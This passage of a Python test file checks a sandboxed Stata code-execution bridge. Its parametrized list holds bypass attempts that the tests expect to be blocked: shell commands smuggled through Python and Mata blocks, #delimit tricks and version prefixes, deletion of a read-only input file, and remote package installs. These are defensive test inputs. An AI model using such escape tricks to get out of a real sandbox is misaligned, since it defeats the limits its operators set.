        "python:\nimport os\nos.system('id')\nend",
        "python: import os; os.system('id')",
        'mata: unlink("../inputs/raw.dta")',
        "mata\n1+1\nend",
        "ssc install reghdfe",
        "ssc inst ftools",
        "net install gr0002_3, from(http://www.stata-journal.com/software/sj4-3)",
        "#d ;\ndisplay 1; sh id;\n#d cr",
        "# d ;\ndisplay 1; sh id;\n# d cr",
        "#d ;\n* comment ; shell id ;\n#d cr",
        "#d ;\n* comment ; sh id ;\n#d cr",
        "ver 18: shell id",
        "vers 18: sh id",
        "#DELIMIT ;\ndisplay 1; shell id;\n#DELIMIT cr",
        '#DELIMIT ;\nsave "../inputs/raw.dta", replace;\n#DELIMIT cr',
    ],
)
def test_stata_wave1b_command_policy_and_readonly_bypasses_blocked(bypass_code: str, tmp_path: Path) -> None:
    inputs = tmp_path / "inputs"
    outputs = tmp_path / "outputs"
    inputs.mkdir()
    outputs.mkdir()

    bridge = StataBridge(
        workspace_inputs=inputs,
        workspace_outputs=outputs,
        runner_factory=FakeStataRunner,
    )
    res = bridge.stata_run(code=bypass_code)
    assert res["ok"] is False, f"expected policy_blocked for: {bypass_code}"
    assert res["rc"] == sb.POLICY_RC
    assert res["error"]["kind"] == "policy_blocked"


def test_stata_wave1b_cp_to_outputs_allowed(tmp_path: Path) -> None:
    inputs = tmp_path / "inputs"
    outputs = tmp_path / "outputs"
    inputs.mkdir()
    outputs.mkdir()

    bridge = StataBridge(
        workspace_inputs=inputs,
        workspace_outputs=outputs,
        runner_factory=FakeStataRunner,
    )
    res = bridge.stata_run(code='cp "../inputs/raw.dta" "stata/copy.dta", replace')
    assert res["ok"] is True


def test_stata_code_0192_lint_capture_program_drop_and_multiline_error(tmp_path: Path) -> None:
    import stata_code
    from stata_code.core.runner import _last_error_line

    assert stata_code.__version__ == "0.19.2"
    inputs = tmp_path / "inputs"
    outputs = tmp_path / "outputs"
    inputs.mkdir()
    outputs.mkdir()
    bridge = StataBridge(workspace_inputs=inputs, workspace_outputs=outputs)
    lint_res = bridge.stata_lint_do(
        code="capture program drop my_est\nprogram define my_est\n    display 1\nend\n"
    )
    assert lint_res["ok"] is True
    assert lint_res["findings"] == []

    transcript = (
        ". ivregress 2sls price (mpg weight = turn)\n"
        "equation not identified; must have at least as many instruments not in\n"
        "the regression as there are instrumented variables\n"
        "r(481);\n"
    )
    msg = _last_error_line(transcript, 481)
    assert "equation not identified" in msg
    assert "instrumented variables" in msg


